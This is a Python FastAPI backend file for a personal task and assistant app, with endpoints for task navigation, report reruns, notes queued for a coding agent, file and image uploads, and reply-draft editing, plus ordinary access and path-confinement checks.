    # ...AND THE TASK THE MOVE PUT ON THE TABLE IS ON SCREEN (assistant_seen, `seen` saying so): a row the rail read ahead is opened by this
    # move alone, and the page posted the touch as a request of its own beside every open (the walk of 2026-12-10)
    # ...AND ITS OPEN RIDES IN THE ANSWER (`open`: task_open's payload): asked beside the move, the open queued in the browser behind the media
    # of the task left (the owner, 2026-12-14: "Takes 10 seconds after clicking next" - 70 requests of pictures, clips and turn files ahead of it)
    # ...AS ITS READ MODEL KEEPS IT (_open_kept: its bytes, encoded once), AND NOT AT ALL WHERE THE PAGE HOLDS IT (`have`: the name of the open
    # it holds of the row it drew at the press - the rail's read ahead): `open` then says only that name, `same`. Every Next and Back built the
    # task's whole open inside the press and sent 1.6 MB of it over the read the page was already drawing (the owner, 2026-12-14: "Instant is
    # the goal for every freaking button")
    opened = None
    if str(tid := (out.get('item') or {}).get('tid') or '').isdigit():
        assistant_seen(int(tid)); out = {**out, 'seen': int(tid)}
        try:
            # ...where the page holds it, the name alone answers: its open is never built for it (a long chat's was 1.2 s of a Back's press)
            if (name := _open_name(int(tid))) and (body.have or {}).get(str(tid)) == name:
                slowwhere.note('open', 'same'); out['open'], old = {'name': name, 'same': True}, True
            # ...AND ONE NOBODY HAS READ YET IS NEVER BUILT IN HIS PRESS: the answer says so (`unread`) and the page reads it behind the move (his live app,
            # 2027-01-01: Next took 6.2 s, 5.7 of them the whole open of a chat of 2,850 rows, and could not be pressed again until it was done)
            elif body.light and not ((k := _opens()[0].get(int(tid))) and name and k[0] == name):
                slowwhere.note('open', 'unread'); out['unread'], old = int(tid), False
            else:
                got, opened = _open_kept(int(tid), name)
                if opened is None: out['open'] = got
                old = opened is not None
            # ...and a read gone old is said so: the page asks for the look behind this answer (task_open_answer `look`), never inside it
            if old and _open_old(int(tid)): out['look'] = int(tid)
        except Exception as e: logger.debug(f'the open of task {tid} did not ride along: {e}')
    # ...and with none warm, what the move wrote (live.wrote): the page reads the rail for it once, never again where a read it holds has it
    resp = _encoded({**out, 'pile': pile, **({} if warm and pile else {'wrote': live_bus.wrote()})})
    return resp if opened is None else Response(resp.body[:-1] + b',"open":' + opened + b'}', media_type='application/json')

def _refused(e: ValueError) -> str:
    """A settle the store turned down, in words: the owner's chat showed "processing membership must be reconciled before
    settlement" under "All read, next" (2026-11-02). Said as the Assistant says it (concierge.clear_refused); anything else as raised."""
    from . import concierge
    why = concierge.clear_refused(e)
    return f'Not marked - {why}.' if why != str(e)[:160] else str(e)

@app.post('/api/walk/start')
def walk_start(body: RailWalkBody = None):
    from . import railwalk
    body = body or RailWalkBody()
    with slowwhere.part('move'): out = railwalk.start(store, ACTOR, press=body.press)
    return _walk_answer(out, body)

@app.post('/api/walk/next')
def walk_next(body: RailWalkBody = None):
    from . import railwalk
    body = body or RailWalkBody()
    # ...his press answers off the rail it knows, as a close does (railwalk._known): an agent at work writes every few seconds, so the cache
    # was empty at almost every Next and the press built the whole rail first (~2 s, 2026-12-03). The page reads the rail behind the answer
    try:
        with slowwhere.part('move'): out = railwalk.next(store, body.from_key, ACTOR, press=body.press, read=body.read, rows=railwalk._known(store))
    except ValueError as e: raise HTTPException(422, _refused(e))
    return _walk_answer(out, body)

@app.post('/api/walk/back')
def walk_back(body: RailWalkBody = None):
    from . import railwalk
    body = body or RailWalkBody()
    with slowwhere.part('move'): out = railwalk.back(store, body.from_key, ACTOR, press=body.press, key=body.key)
    return _walk_answer(out, body)

@app.post('/api/walk/open')
def walk_open(body: RailWalkBody):
    from . import funnel, railwalk
    if body.level: return _walk_answer(railwalk.section(store, body.level, ACTOR, press=body.press), body)
    if not body.key: raise HTTPException(422, 'a key or a section is required')
    # A ROW CLICKED ANSWERS WITHOUT BUILDING THE RAIL (the owner, 2026-11-04: "i clicked a watching task and there is no next/back thing
    # yet? took a long time to light up"): opening a row reads its "+N", and that write made the answer build the whole rail before it
    # went - Back and Next stand greyed until a move lands, ~0.5 s of a click on 450 rows, more on a real home. The rail it opened is
    # the one on screen; the cached one rides when nothing moved, else the page reads it after the answer has drawn
    with slowwhere.part('move'): out = railwalk.open(store, body.key, ACTOR, press=body.press, at=body.from_key, back=body.back)
    return _walk_answer(out, body, along=funnel.warm(store))

@app.post('/api/walk/leave')
def walk_leave(body: RailWalkBody):
    from . import railwalk
    if not body.key or not body.how: raise HTTPException(422, 'a key and how it is left are required')
    try:
        with slowwhere.part('move'): out = railwalk.leave(store, body.key, body.how, ACTOR, press=body.press, note=body.note, until=body.until, away=body.away)
    except LookupError as e: raise HTTPException(404, str(e))
    except ValueError as e: raise HTTPException(422, _refused(e))
    except RuntimeError as e: raise HTTPException(409, str(e))
    # ...and the card wears what its press did, from the server too, so a reload draws it: "All read, next" on an fyi batch folded with its
    # badge on the page and lost it on the next read (concierge._stamp_next). A button's own word, never free text
    if body.pressed and body.pressed in buttons.labels():
        from . import concierge, general
        concierge._stamp_next(store, general.dock_task(store, ACTOR)[0]['TaskId'], body.key, body.pressed)
    return _walk_answer(out, body)

class ArriveBody(BaseModel): leaving: bool = False; keep: bool = False

@app.post('/api/concierge/arrive')
def concierge_arrive(body: ArriveBody = ArriveBody()):
    """The owner is in front of the chat (the page opened, the window got focus) or just left it. The first time on a new
    day, or back after a long gap, the chat opens with the day in a breath (welcome.arrive) - code, never a model call."""
    from . import welcome
    return welcome.arrive(store, actor=ACTOR, leaving=body.leaving, keep=body.keep)

@app.post('/api/reports/{sid}/rerun')
def report_rerun(sid: int, request: Request):
    """Run one report now and hand back what it produced - the assistant's door (an agent token may
    not touch /api/sources, and should not: this changes no configuration). The report lands on the
    Timeline exactly as a scheduled run would. The Assistant's alone among sessions: any task's agent could
    run the Advisor or any report by it (the red team, 2026-11-24, T7)."""
    dock = store.get_setting('assistant_dock_task_id')
    if guard.scope_of(cfg['server'], request.headers) != guard.OWNER and not (str(dock or '').isdigit() and guard.owns_task(cfg['server'], request.headers, int(dock))):
        # ...A TASK'S AGENT ASKS, ON ONE CARD (the owner, 2026-11-25: "for security issues, wouldn't you ask the user to allow it?"): a run of
        # his own saved report or routine hands nothing to the agent but its result - his press runs it, as his Run now does
        tid = guard.session_tid(cfg['server'], request.headers)
        src = store.get_source(sid)
        if tid is None or not store.get_task(tid) or not src or src.get('Channel') != 'report':
            raise HTTPException(403, "agents cannot do this: running a report again is the owner's press, or the Assistant's")
        # ...and one that only reads is read now, as its `routines` tool reads it (workflows.run_now - one rule, rule 9: a read runs with no card)
        from .workflows import run_now
        try: q = run_now(store, tid, src)
        except ValueError as e: raise HTTPException(422, str(e))
        return JSONResponse({'ok': True, 'queued': True, **q}, status_code=202) if 'review' in q else {'ok': True, 'output': q['says']}
    return _rerun_report(sid)


def _spawn_rerun(fn):
    """The rerun's own thread door, so a test can run the work inline without patching the global
    Thread class - which left a refresh thread unjoinable in a later test's teardown (2026-09-18)."""
    threading.Thread(target=fn, daemon=True).start()


def _rerun_report(sid: int, asked: dict | None = None, by: str = 'manual') -> dict:
    """The rerun itself. `asked` is the chat the ask came from (remote_assistant.asking): a run started
    from WhatsApp used to land on the Timeline and tell the chat nothing (the owner, 2026-09-18: "would
    that come back?"). When it lands, that chat gets the summary. `by`: who pressed it - the owner's
    Run now, or the assistant (_run_operation) - written on a workflow's task as what started it."""
    src = store.get_source(sid)
    if not src or src.get('Channel') != 'report': raise HTTPException(404, 'no such report')
    try: title = json.loads(src.get('ConfigJson') or '{}').get('title') or src.get('Address')
    except ValueError: title = src.get('Address')
    # A WORKFLOW RUN IS A TASK, not a report landing later (the owner, 2026-10-08: "when you hit run now it should not
    # be like report that runs in background but the task should show up in assistant canvas"): it is made now, its
    # agent starts on its own thread, and the page is handed the task to open. From a phone too - that road ran it as a
    # report, blocking on the agent's first turn, and a workflow with a checkout was filed under Reports (workflows.run).
    # The chat hears the task's ref in the receipt (concierge: "started as TQ-..."), at once - nothing lands later to tell it
    from . import workflows
    if workflows.is_workflow(src) and workflows.definition(store, src)['type'] == 'agent':
        out = workflows.run(store, src, actor=ACTOR, trigger='phone' if asked else by, background=True)
        return {'queued': not out.get('busy'), 'sourceId': sid, 'title': title, 'workflow': True, 'task_id': out['task_id'], 'ref': out['ref'],
                'busy': bool(out.get('busy')), 'link': f"#task={out['task_id']}"}
    def work():
        # the one road (reports.run_one): a manual run is extra - it never uses up the report's schedule
        try: out = run_one(store, src, _llm(), trigger='manual')
        except Exception as e:
            logger.warning(f'rerun of report {sid} failed: {e}'); out = {'error': str(e)[:300], 'failed': True}
        # ...left on the report, where the Advisor and the chat read it - a run has no task to carry it (failures.record_on)
        if out.get('failed') or out.get('error'):
            try: failures.record_on(store, 'source', sid, kind='report.run', error=out.get('error') or 'the run failed', what=f'{title} did not run', name=title)
            except Exception as e: logger.debug(f'the failed run of report {sid} was not recorded: {e}')
        if asked:
            from . import remote_assistant
            said = str(out.get('summary') or out.get('said') or out.get('error') or out.get('subject') or 'done').strip()
            failed = bool(out.get('failed') or out.get('error'))
            text = (f"{title} {'could not run' if failed else 'is already running' if out.get('busy') else 'landed'}: {said[:900]}"
                    + (f"\n\nIt is in the pipe. Say \"read {title}\" for the whole thing." if out.get('message_id') else ''))
            try: remote_assistant.send(store, asked['channel'], asked['chat'], text, asked.get('connector_id'))
            except Exception as e: logger.warning(f'the landed report could not reach {asked.get("channel")}: {e}')
    # queued, not awaited: the report lands on the Timeline like a scheduled run, and the pipe picks it up
    _spawn_rerun(work)
    try: cfg = json.loads(src.get('ConfigJson') or '{}') or {}
    except ValueError: cfg = {}
    from .reports import run_lands
    return {'queued': True, 'sourceId': sid, 'title': cfg.get('title') or src.get('Address'), 'lands': run_lands(cfg)}

@app.get('/api/concierge/chips')
def concierge_chips(key: str):
    """The action words one item carries - chips_for, read only. The Assistant Game offers an item the same
    words the chat would put under it, gated the same way (cannot()), without surfacing it: asking what you
    COULD do with a thing is not reading it, so nothing is marked and the walk does not move."""
    from . import concierge, funnel
    item = funnel.next_item(store, key, include_surfaced=True) or funnel.item_for_key(store, key)
    if not item: raise HTTPException(404, 'that one is not in the pipe any more')
    return {'key': key, 'chips': concierge.chips_for(store, item)}

@app.get('/api/advice')
def advice_for(key: str):
    """The filled button of the item keyed `key` (rulebook.status): a task's or a message's own recommended move (rulebook.recommended,
    by 'agent') - or {"none": why} where nothing is lit (an idea row among them)."""
    from . import rulebook
    return rulebook.status(store, key)


class ConciergeProposeBody(BaseModel):
    verb: str; key: str; text: str | None = None; table: bool = False; exact: bool = False; revision: str | None = None
    # A BUTTON PRESSED ON THE DESK (concierge.propose_direct `press`): it runs at once, with no line in the owner's name and no card to confirm
    press: bool = False
    # THE AGENT BOX'S ANSWERS (RunForm.AgentAsk): which brain and model a hand-off runs on - the words ride in `text`
    agent: str | None = None; brain: str | None = None; pick: str | None = None; model: str | None = None
    files: list[str] = []           # ...and what he attached on that box, beside the words (a hand-off's, AGENT_PICKS)
    also: list[str] = []            # ...and the other items on its box beside this one (an FYI handful's lines): the task's material too, never his words
    line_id: str | None = None      # ...and the name his page drew his line by at the press (DispatchBody.line_id)

@app.post('/api/concierge/propose')
def concierge_propose(body: ConciergeProposeBody):
    """A card's own button on one entry: the same proposal the words would make (PW-151), confirmed the same way."""
    from . import concierge
    if body.revision:                                   # a filled button carries the stamp it was decided at: a moved item refuses it
        from . import rulebook
        tgt = rulebook.target_of(store, body.key)
        if tgt and rulebook.revision(store, *tgt) != body.revision:
            raise HTTPException(409, 'That one changed since its button was filled - read it again before pressing.')
    picks = {'agent': body.agent, 'brain': body.brain, 'pick': body.pick, 'model': body.model, 'files': prompt_images(body.files), 'also': body.also, 'line_id': body.line_id}
    try: return concierge.propose_direct(store, body.verb, body.key, body.text or '', ACTOR, table=body.table, exact=body.exact, picks=picks, press=body.press)
    except ValueError as e: raise HTTPException(422, str(e))

class SetupBody2(BaseModel): text: str

@app.post('/api/concierge/setup')
def concierge_setup(body: SetupBody2, background: BackgroundTasks):
    """'Set up X': a walk-through task with the owner's words, and the walk STARTS."""
    from . import concierge, general
    try: made = concierge.setup_task(store, body.text, ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))
    # marked HERE, not in the background task: the pane loads its snapshot within a second of this
    # response and has to be told that a session is coming, or it stops looking for one
    turnend.start(store, made['taskId'])
    background.add_task(_walk_opens, made['taskId'], body.text)
    return made


# What the walk is told first: a fact of where he is, never the owner's words -
# their ask is already the one human comment on the task, and repeating it back as a second user
# turn is the conversation talking to itself.
WALK_OPENING = "The owner just asked for this in the Assistant chat and is watching this conversation now."


def _walk_opens(task_id: int, text: str):
    """A set-up walk-through actually starts, right after the response, so the chat is already
    bound to it on screen. It used to open a task and say "open it when you want to start", which
    left the owner holding a cold row and doing the walking themselves (the owner, 2026-09-10:
    "it's supposed to walk me through this?").

    Never raises. A walk that could not start costs a sentence, and the task is still there to be
    opened by hand - which is exactly where this stood before."""
    from . import concierge, general
    try:
        if general.session_for(task_id): return          # already in conversation - not ours to interrupt
        if not general.provider_options(store):
            # a session with no brain parks forever, looking live
            logger.info(f'no AI connector, so the walk-through {task_ref(task_id)} cannot start')
            _walk_cannot(task_id, 'No AI is connected yet, so I cannot start the walk. Connect one under '
                                  f"{words.name('ai')} and ask me again.")
            return
        try:
            if concierge.walk_is_external(store, text): store.tag_task(task_id, general.SETUP_EXTERNAL, actor=ACTOR)
            general.start_session(store, task_id, actor=ACTOR).send_prompt(WALK_OPENING, as_owner=False, echo=False)
        except Exception as e:
            general.drop_session(task_id)                # and never leave half a session behind
            logger.info(f'the walk-through {task_ref(task_id)} could not start: {str(e)[:200]}')
            # ...and it says so in the conversation. Logged only, a walk that died on its first
            # breath is indistinguishable from one still thinking: an empty pane either way.
            _walk_cannot(task_id, f'The walk could not start: {str(e)[:200]}')
    finally:
        turnend.unstart(store, task_id)


def _walk_cannot(task_id: int, why: str):
    from . import general
    try: store.add_comment(task_id, 'assistant', general.ASSISTANT_TYPE, why)
    except Exception as e: logger.debug(f'the walk {task_ref(task_id)} could not report its own failure - {e}')

@app.post('/api/concierge/act')
def concierge_act(body: ConciergeActBody):
    from . import concierge
    try: return concierge.act(store, body.key, body.verb, ACTOR, _llm(), body.hours)
    except ValueError as e: raise HTTPException(422, str(e))

# ── the waiting room: notes for a working agent, delivered when it stops (waitroom.py) ──
@app.get('/api/tasks/{tid}/waitroom')
def waitroom_list(tid: int):
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    return {'data': store.waitroom(tid), 'state': waitroom.state(store, tid)[0]}

@app.post('/api/tasks/{tid}/waitroom')
def waitroom_add(tid: int, body: dict):
    """Queue a note for this task's agent. It is typed in the moment the agent parks at its
    prompt - and at once, as the answer, when it is already parked on a question for you."""
    from . import general            # ...by the one road into the agent (general.to_agent), kept for its next stop
    # ...with the files he attached, as files beside his words - only ones this server kept (prompt_images); the receipt names what went
    files = prompt_images((body or {}).get('files'))
    try: out = general.to_agent(store, tid, str((body or {}).get('text') or ''), ACTOR, frm='owner', wake=False, owner=(body or {}).get('owner') or None,
                                files=files or None)
    except ValueError as e: raise HTTPException(422, str(e))
    return {**out, 'files': files} if files and isinstance(out, dict) else out

@app.post('/api/tasks/{tid}/waitroom/bulk')
def waitroom_bulk(tid: int, body: dict):
    """A pasted list - one prompt per line - becomes that many notes, in order. With the drip on
    (Settings -> Coding agent) each lands as its own turn when the agent stops."""
    try: return waitroom.add_many(store, tid, str((body or {}).get('text') or ''), ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))

_IMG_EXT = {'image/png': 'png', 'image/jpeg': 'jpg', 'image/gif': 'gif', 'image/webp': 'webp'}
IMG_MAX = 12 * 1024 * 1024

@app.post('/api/tasks/{tid}/waitroom/image')
async def waitroom_image(tid: int, request: Request):
    """A screenshot pasted into the Tell-the-agent box, posted as the raw body (no multipart
    dependency, like /api/voice/transcribe). The pty carries text only, so the image goes to
    disk in the task's own folder (outputs.take_in) and the NOTE names the file - a coding
    CLI reads images from a path (Claude Code's Read does), which is how it gets to see it."""
    return await _save_prompt_image(tid, request)


@app.post('/api/prompt-image')
async def prompt_image(request: Request):
    """An image for a prompt that has no task yet - the New box, the chat line, Continue (the owner, 2026-09-30: "can't attach
    images ... to write this prompt?"). Same bytes-as-body contract as the waitroom; the prompt names the path it returns."""
    return await _save_prompt_image(None, request)


@app.post('/api/prompt-file')
async def prompt_file(request: Request):
    """ANY FILE for a prompt (the owner, 2026-11-05: "does drop in the prompt box attach it in all prompt boxes?"): a PDF, a sheet, a log,
    dropped, pasted or picked into any box - the image road's bytes-as-body contract and its 12 MB cap, the name in X-File-Name. Saved
    under attachments/prompt/ like a picture, so the same prompt_images check is the one that lets its path reach a prompt."""
    data = await request.body()
    if not data: raise HTTPException(422, 'no file in the request')
    if len(data) > IMG_MAX: raise HTTPException(413, 'file over 12 MB - send a smaller one')
    name = _upload_name(request) or 'file'
    d = config.home() / 'attachments' / 'prompt' / time.strftime('%Y%m')
    p = d / f'{time.strftime("%Y%m%d-%H%M%S")}-{secrets.token_hex(3)}-{name}'
    def keep(): d.mkdir(parents=True, exist_ok=True); p.write_bytes(data)
    await run_in_threadpool(keep)
    return {'path': str(p), 'size': len(data), 'name': name}


def prompt_images(paths) -> list[str]:
    """The paths a prompt may name: only files this server saved under attachments/ - a path from the page is never a read of
    anything else on the disk."""
    root, out = (config.home() / 'attachments').resolve(), []
    for raw in (paths or [])[:8]:
        try:
            p = Path(str(raw)).resolve()
            if p.is_file() and p.is_relative_to(root): out.append(str(p))
        except (OSError, ValueError): continue
    return out


def _upload_name(request: Request, ext: str = '') -> str:
    "The owner's own name for an upload (X-File-Name), made safe - with `ext`, that extension - or '' where none was sent."
    from urllib.parse import unquote
    name = re.sub(r'[^\w.\- ]+', '_', Path(unquote(request.headers.get('x-file-name') or '')).name).strip(' .')[:80]
    return f'{Path(name).stem[:72].strip(" .")}.{ext}' if name and ext and Path(name).stem.strip(' .') else name if not ext else ''


async def _save_prompt_image(tid: int | None, request: Request):
    """Store an image that will be named in a CLI prompt, from any prompt surface. The store and the disk off the loop."""
    if tid is not None and not await run_in_threadpool(store.get_task, tid): raise HTTPException(404, 'task not found')
    mime = (request.headers.get('content-type') or '').split(';')[0].strip().lower()
    ext = _IMG_EXT.get(mime)
    if not ext: raise HTTPException(415, 'paste a PNG, JPEG, GIF or WebP image')
    data = await request.body()
    if not data: raise HTTPException(422, 'no image in the request')
    if len(data) > IMG_MAX: raise HTTPException(413, 'image over 12 MB - crop it')
    d = config.home() / 'attachments' / ('waitroom' if tid is not None else 'prompt') / (str(tid) if tid is not None else time.strftime('%Y%m'))
    d.mkdir(parents=True, exist_ok=True)
    # ...UNDER HIS NAME FOR IT where the page sent one, as any file is (prompt_file): a picture's pill on his line, and its copy in the task's
    # folder (outputs.take_in), read "20991231-235959-abc123.png" where his box had said "shot.png" (the stress round of New's attachments)
    name = _upload_name(request, ext)
    p = d / (f'{time.strftime("%Y%m%d-%H%M%S")}-{secrets.token_hex(3)}' + (f'-{name}' if name else f'.{ext}'))
    def keep():
        p.write_bytes(data)
        if tid is not None: store.audit('task', tid, 'waitroom_image', ACTOR, detail={'path': str(p), 'size': len(data)})
    await run_in_threadpool(keep)
    # ...ON A TASK IT IS THE TASK'S OWN (outputs.take_in, as a line's attached file is): its path is typed for the agent to Read, and one left
    # under attachments/ was refused as Taskuary's own data (readgate) - the agent never saw the screenshot it was handed
    if tid is not None:
        from . import outputs
        p = (await run_in_threadpool(outputs.take_in, tid, [p]))[0]
    return {'path': str(p), 'size': len(data)}


@app.post('/api/terminals/{sid}/image')
async def terminal_image(sid: str, request: Request):
    """Paste a screenshot into xterm's prompt: save it and return the local path to type."""
    t = hub_term.get(sid)
    if not t: raise HTTPException(404, 'terminal not found')
    if not t.task_id: raise HTTPException(422, 'this terminal is not attached to a task')
    return await _save_prompt_image(t.task_id, request)

@app.delete('/api/tasks/{tid}/waitroom/{wid}')
def waitroom_drop(tid: int, wid: int):
    store.drop_waiting(wid, tid)
    return {'ok': True}

@app.post('/api/reviews/{rid}/release')
def release_review(rid: int):
    """Answer now without waiting for the session. A held draft is one the agent's findings are
    supposed to rewrite - but sometimes the sender just needs telling something today, and a
    reply held behind an agent that never finished is worse than an early one."""
    rv = store.get_review(rid)
    if not rv: raise HTTPException(404, 'review not found')
    if rv['Status'] != 'held': raise HTTPException(422, 'this one is not being held')
    if not store.unhold_review(rid, 'released by you - answered without waiting for the session'):
        raise HTTPException(409, 'this reply could no longer be released')
    store.audit('review', rid, 'release', ACTOR)
    return {'ok': True}


class EnvelopeBody(BaseModel): mode: str | None = None; to: list[str] | None = None; cc: list[str] | None = None

@app.put('/api/reviews/{rid}/envelope')
def set_review_envelope(rid: int, body: EnvelopeBody):
    """Reply all / Reply to, and editable To/CC, kept with the draft so approval sends exactly this (PW-063/064)."""
    rv = store.get_review(rid)
    if not rv: raise HTTPException(404, 'review not found')
    if rv.get('Status') not in ('pending', 'held'): raise HTTPException(409, 'this reply has already been decided')
    # one of the TASK's emails (slots.py) has no message to answer: its recipient is the slot's own, corrected here
    if rv.get('Kind') == 'slot':
        if body.to is None: raise HTTPException(422, 'give the address this email goes to')
        from . import slots
        try: env = slots.readdress(store, rv, body.to, ACTOR)
        except ValueError as e: raise HTTPException(422, str(e))
        store.audit('review', rid, 'envelope', ACTOR, detail={'to': env['to']})
        return env
    from .continuity import answers
    m = store.get_message(mid) if (mid := answers(rv)) else None
    if not m or str(m.get('Channel') or '').lower() != 'email': raise HTTPException(422, 'only an email reply has a recipient envelope')
    env = store.review_envelope(rid) or outbound.reply_envelope(store, m) or {}
    if body.mode: env = outbound.reply_envelope(store, m, mode=body.mode) or env
    # ..."Erin Blake <erin@…>" is the address in it: the To line wears the name, and saved back whole it was kept as the address
    from email.utils import parseaddr
    def clean(seq):
        out = []
        for a in seq or []:
            a = (parseaddr(str(a or ''))[1] or str(a or '')).strip().lower()
            if a and '@' in a and a not in out: out.append(a)
        return out
    if body.to is not None: env['to'] = clean(body.to)
    # ...and whoever moved up to To leaves CC: the back office readdressed to stayed copied as well (2026-10-29)
    env['cc'] = [a for a in (clean(body.cc) if body.cc is not None else env.get('cc') or []) if a not in env.get('to', [])]
    if not env.get('to'): raise HTTPException(422, 'a reply needs at least one recipient')
    store.set_review_envelope(rid, env); _owners(rid)
    store.audit('review', rid, 'envelope', ACTOR, detail={'mode': env.get('mode'), 'to': env.get('to'), 'cc': env.get('cc')})
    return env

@app.post('/api/reviews/{rid}/by-email')
def review_by_email(rid: int):
    "A chat reply that has to carry a file goes as the same card by email - its words and files kept (wrapup.by_email)."
    from .wrapup import by_email
    if not store.get_review(rid): raise HTTPException(404, 'review not found')
    out = by_email(store, rid, ACTOR)
    if out.get('ok'): _owners(rid)
    return out

def _owners(rid: int):
    "The owner's hand is on this draft (an edit, a readdress, a file): theirs now, never held as an earlier agent session's (wrapup.stale_draft)."
    from .wrapup import OWNER_SID
    if (store.get_review(rid) or {}).get('DraftSid') != OWNER_SID: store.set_review_sid(rid, OWNER_SID)     # ...once: not again at every pause

class HeldBody(BaseModel): edit: dict | None = None
@app.post('/api/reviews/{rid}/held')
def hold_review_edit(rid: int, body: HeldBody):
    "What he has typed into a waiting card, kept as he types it (store.hold_review_edit) - nothing is decided or sent, and the draft stays as filed."
    rv = store.get_review(rid)
    if not rv: raise HTTPException(404, 'review not found')
    ok = store.hold_review_edit(rid, body.edit)
    if ok and body.edit and rv.get('Kind') != 'action': _owners(rid)
    return {'ok': ok}

@app.patch('/api/reviews/{rid}')
def save_review_text(rid: int, body: TextBody):
    """Save what is in the reply box without deciding or sending it - exactly as written: what he left there is his,
    nothing signed or cut (signing it again here put the block under his own "Thanks, Alex", 2026-11-17)."""
    rv = store.get_review(rid)
    if not rv: raise HTTPException(404, 'review not found')
    if rv.get('Status') not in ('pending', 'held'):
        raise HTTPException(409, 'this reply has already been decided')
    text = str(body.body or '')[:50_000]
    store.save_review_draft(rid, text); _owners(rid)
    store.audit('review', rid, 'edit_draft', ACTOR, detail={'characters': len(text)})
    return {'ok': True, 'draft': text}

def _llm(target_store=None):
    target_store = target_store or store
    try:
        from .llm import build_llm
        return build_llm(target_store, job='triage')
    except Exception:
        return None

@app.post('/api/ingest/push')
def push(body: MsgBody):
    """AN ARRIVAL LANDS AT ONCE, AND TRIAGE READS IT NEXT - the mail poll's own road (ingest.deferred, then the store's drain): stored
    and on the timeline wearing "triaging" before any model is asked, judged beside the others in the drain's lanes. Judged inside the
    request, every push held its caller 4-9 s on the model, and twenty pushed back to back took two and a half minutes to land.
    `wait` is a caller that needs the verdict in its answer (the task it was put on): judged in its own request, as a poll outside deferred() is."""
    m = body.model_dump()
    wait = m.pop('wait')
    m['external_id'] = m.get('external_id') or f'api:{datetime.now().isoformat()}'
    m['sent_at'] = m.get('sent_at') or datetime.now().isoformat(sep=' ', timespec='seconds')
    atts = [{**a, 'id': i, 'size': a['size'] or len(a['contentBytes']) * 3 // 4} for i, a in enumerate(m.pop('attachments'))]
    from .channels import arrive, att_marks
    from . import ingest as ingest_mod
    msg = {**m, **({'mail_meta': att_marks(atts)} if atts else {})}
    if wait: out = arrive(store, msg, atts, llm=_llm())
    else:
        with ingest_mod.deferred(): out = arrive(store, msg, atts)
        if out['status'] == 'queued': _drain_worker(store).submit(fresh=[m['channel']], only_fresh=True)
    return {**out, 'ref': task_ref(out['task_id']) if out.get('task_id') else None}

@app.post('/api/messages/retriage-failed')
def retriage_failed():
    """RETRY ALL: every message whose triage failed, oldest first, whatever its age and however often it was tried. The
    automatic sweep reaches one day back and four tries, so a brain that failed on every call for a day (the ChatGPT-plan
    stream read as bytes) left that day as "AI triage failed" for good, and only one row at a time could be retried (the
    owner, 2026-10-06: "i refreshed the app but it did not retriage??"). Off the request - a day of mail is minutes of
    calls - and it stops at the first failure, as the sweep does, so a brain still down costs one call."""
    brain = _llm()
    if not brain: raise HTTPException(422, 'no triage AI is available - check Connections and Settings')
    n = len(store.stranded_triage_failures(500))
    from . import ingest as ingest_mod
    if n: threading.Thread(target=ingest_mod.retry_failed_triage, args=(store, brain), kwargs={'limit': 500, 'hours': 0, 'tries': 0},
                           daemon=True, name='retriage-all').start()
    return {'count': n}


@app.post('/api/messages/{mid}/retriage')
def retriage_message(mid: int):
    """Run a safely-filed triage failure through the current brain again.

    It reuses the stored message row, so no connector fetch and no duplicate message are involved.
    claim_retriage is the compare-and-set that prevents a double click creating two tasks.
    """
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    # the error state is retriable whether or not the failed follow-up is linked to a task; a
    # legacy failure still stored as a taskless filed row is recognised by its diagnostic
    if m.get('Status') != 'error':
        if m.get('TaskId') is not None:
            raise HTTPException(409, 'this message already belongs to a task')
        routes = store.message_routes(mid)
        last = routes[-1] if routes else {}
        if not re.search(r'\btriage\b.*(?:failed|could not read)', str(last.get('Reason') or ''), re.I):
            raise HTTPException(409, 'retry is only available after triage failed')
    brain = _llm()
    if not brain:
        raise HTTPException(422, 'no triage AI is available - check Connections and Settings')
    if not store.claim_retriage(mid):
        raise HTTPException(409, 'triage is already retrying this message')
    from . import ingest as ingest_mod
    try:
        out = ingest_message(store, {**ingest_mod._from_row(m, store), '_mid': mid},
                             actor=ACTOR, llm=brain)
    except Exception as e:
        # Most AI failures are deliberately recorded as errors by ingest_message. This catches only
        # an unexpected pipeline failure so Retry never leaves the row spinning forever.
        now = store.get_message(mid) or {}
        store.arrive(mid, now.get('TaskId'), 'error', decided=True)
        store.add_route(mid, now.get('TaskId'), 'file', None,
                        f'triage retry failed ({str(e)[:200]}) - unclassified; retry available', [], 'triage',
                        parse_error=str(e)[:1000])
        raise HTTPException(422, str(e)[:300])
    return {**out, 'ref': task_ref(out['task_id']) if out.get('task_id') else None}

@app.get('/api/sources')
def sources():
    # default_repo rides along so the Board's repo picker preselects it; a report carries its route in
    # the server's own words, so the page never re-derives the rules (reports.route_words)
    from .reports import route_words, schedule_words
    from . import githubroute
    rows = store.list_sources(active_only=False)
    githubroute.annotate(store, rows)
    for r in rows:
        if r.get('Channel') != 'report': continue
        # ...and its clock in the server's one phrase (reports.schedule_words): the page draws it, never says it again
        try:
            from . import workflows
            c = json.loads(r.get('ConfigJson') or '{}')
            if workflows.is_workflow(c) and 'auto_email_to' not in c:
                c['auto_email_to'] = ', '.join(sorted(workflows.automatic_recipients(store, c)))
                r['ConfigJson'] = json.dumps(c)
            r['RouteWords'], r['ScheduleWords'] = route_words(c), schedule_words(c)
        except ValueError: pass
    return {'data': rows, 'default_repo': (cfg.get('github') or {}).get('default_repo')}

@app.post('/api/schedule-words')
def schedule_words_of(body: dict):
    """A clock the editor holds and has not saved, said as every surface says it once saved (reports.schedule_words) - with why the
    scheduler could not read it, if it could not (schedule_error)."""
    from .reports import schedule_error, schedule_words
    c = body.get('cfg') if isinstance(body.get('cfg'), dict) else {}
    return {'words': schedule_words(c), 'error': schedule_error(c)}

@app.post('/api/sources')
def save_source(body: SourceBody):
    fields = {k: (int(v) if k == 'Active' else v) for k, v in body.model_dump().items() if v is not None}
    # Owner is PROVENANCE - who or what put this row here - and only a CREATE sets it. It was set
    # on every save, and `Owner` is in SOURCE_COLS, so an ordinary Reports-tab save (and the on/off
    # toggle, which posts {SourceId, Active}) silently took the row over: a Telegram chat lost the
    # "discovered: <title>" name ConnectorsView prints, and a seeded row stopped being seeded -
    # which moved the app's own Assistant off its Timeline thread and re-namespaced its ideas
    # (assistant.seeded_source). Editing a row has never been a reason to reassign it.
    if not fields.get('SourceId'): fields.setdefault('Owner', ACTOR)
    # A paired WhatsApp account sees everything its owner does - forty groups and every DM - so
    # there is no catch-all for it; each chat is listed or it does not come in (the owner,
    # 2026-09-17). Telegram keeps its '*': a bot only hears the chats it was added to.
    #
